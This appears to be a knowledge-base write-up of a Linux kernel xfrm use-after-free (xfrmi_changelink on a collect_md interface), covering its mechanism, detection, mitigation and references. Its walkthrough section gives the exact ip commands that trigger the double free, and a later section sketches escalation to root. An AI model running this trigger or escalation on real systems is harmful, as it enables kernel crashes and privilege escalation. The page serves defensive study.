# XFRM xfrmi_changelink UAF (CVE-2025-39965)

> `xfrmi_changelink()` failed to reject changes on a `collect_md` xfrm interface, letting that special device be inserted into the regular xfrmi hash while still owned by the per-netns `collect_md` pointer — a double free (use-after-free) at network-namespace teardown.

!!! warning "CVE identifier note"
    The xfrmi_changelink / `collect_md` use-after-free described here is tracked in
    NVD as **CVE-2025-38500**, fixed by mainline commit
    `a90b2a1aaacbcf0f91d7e4868ad6c51c5dee814b`. The alias **CVE-2025-39965** is used
    by some trackers for an adjacent xfrm fix; treat the *bug* (xfrmi_changelink on
    `collect_md`) as the authoritative subject and verify the exact CVE-to-commit
    mapping against your distribution's advisory before relying on the number.

## Mechanism

!!! note "Invariant: a collect_md xfrm interface is owned by exactly one pointer"
    An xfrm interface created with the `collect_md` property is a singleton per
    network namespace. It is reachable *only* through `xfrmi_net->collect_md_xfrmi`
    and is deliberately kept out of the normal `xfrmi_net->xfrmi` hash. The
    `collect_md` property may be set **only at device creation**; therefore
    `xfrmi_changelink()` (the link-change path) must reject any attempt to modify
    such an interface.

    The bug: the guard that enforces this was only reached on the branch where the
    interface was found via `xfrmi_locate()` — and `xfrmi_locate()` deliberately does
    **not** return the `collect_md` interface. So when `changelink` was invoked on the
    `collect_md` device, the check was skipped. The code then placed the singleton
    into the `xfrmi_net->xfrmi` hash *in addition to* it still being referenced by
    `collect_md_xfrmi`. Now two owners point at one `struct xfrm_if`.

    When the network namespace is torn down, both owners free the same object: the
    hash walk frees it, and the `collect_md` teardown frees it again — a double free,
    observable as a UAF / kernel panic during device unregistration. See
    [refcount-imbalance-uaf](refcount-imbalance-uaf.md) for the general shape.

The fix moves the collect_md check earlier, using the `xi` already available from
`netdev_priv()`, so `xfrmi_changelink()` fails *before* any list insertion when the
target is a `collect_md` interface. The affected file is
`net/xfrm/xfrm_interface_core.c`.

## Walkthrough

This is reachable by a context with `CAP_NET_ADMIN` over a network namespace (for
example root inside an unprivileged user namespace that owns the netns). Run only in
an authorized lab.

1. Create a `collect_md` xfrm interface inside a fresh network namespace:

   ```console
   # ip netns add lab
   # ip netns exec lab ip link add xfrm-md type xfrm if_id 1 collect_md
   # ip netns exec lab ip -d link show xfrm-md
   xfrm-md@NONE: <NOARP> ... xfrm if_id 0x1 collect_md ...
   ```

2. On a vulnerable kernel, "change" the link. Because the guard is skipped, this
   succeeds instead of returning `-EINVAL`, double-listing the singleton:

   ```console
   # ip netns exec lab ip link set xfrm-md type xfrm if_id 2
   ```

   On a **patched** kernel the same command fails cleanly:

   ```console
   RTNETLINK answers: Invalid argument
   ```

3. Free the namespace to detonate the double free. Deleting the netns runs the
   teardown path that frees the now doubly-owned interface twice:

   ```console
   # ip netns del lab
   ```

   A KASAN kernel reports the double free / UAF during unregistration:

   ```
   BUG: KASAN: slab-use-after-free in xfrmi_dev_uninit / netdev teardown
   Call Trace:
    ...
    xfrmi_exit_batch_rtnl
    cleanup_net
   ```

??? example "Turning the double free into a primitive"
    A double free of a fixed-size `struct xfrm_if` object can be escalated with the
    usual heap techniques: reclaim one of the two freed slots with a controlled
    object ([slab-grooming](slab-grooming.md),
    [kmalloc-cache-feng-shui](kmalloc-cache-feng-shui.md)), or convert to a
    cross-cache page-level primitive ([cross-cache-attack](cross-cache-attack.md)).
    The control path ends in the usual [commit-creds](commit-creds.md) for root.

## Detection

- KASAN/`CONFIG_SLUB_DEBUG` flags the slab-use-after-free at netns teardown.
- Behaviorally: an unprivileged process that creates a user+net namespace, adds a
  `collect_md` xfrm interface, issues an `RTM_NEWLINK` change on it, then deletes the
  namespace, is the exact trigger sequence.

## Mitigation

- Apply the fix (`a90b2a1aaacbcf0f91d7e4868ad6c51c5dee814b`) and its stable
  backports; the change makes `xfrmi_changelink()` reject `collect_md` interfaces.
- Where unprivileged user namespaces are not required, restrict them
  (`kernel.unprivileged_userns_clone=0` on distros that ship it) to remove the
  `CAP_NET_ADMIN`-in-namespace path.
- General slab hardening (`CONFIG_SLAB_FREELIST_HARDENED`, `init_on_free=1`) raises
  the cost of weaponizing the freed object.

## References

- [NVD: CVE-2025-38500 (xfrmi_changelink collect_md use-after-free)](https://nvd.nist.gov/vuln/detail/CVE-2025-38500)
- [Vigilance.fr: Linux kernel use-after-free via xfrmi_changelink()](https://www.globalsecuritymag.com/vigilance-fr-linux-kernel-use-after-free-via-xfrmi_changelink-analyzed-on-13-08.html)
- [SUSE security: CVE-2025-38500](https://www.suse.com/security/cve/CVE-2025-38500.html)
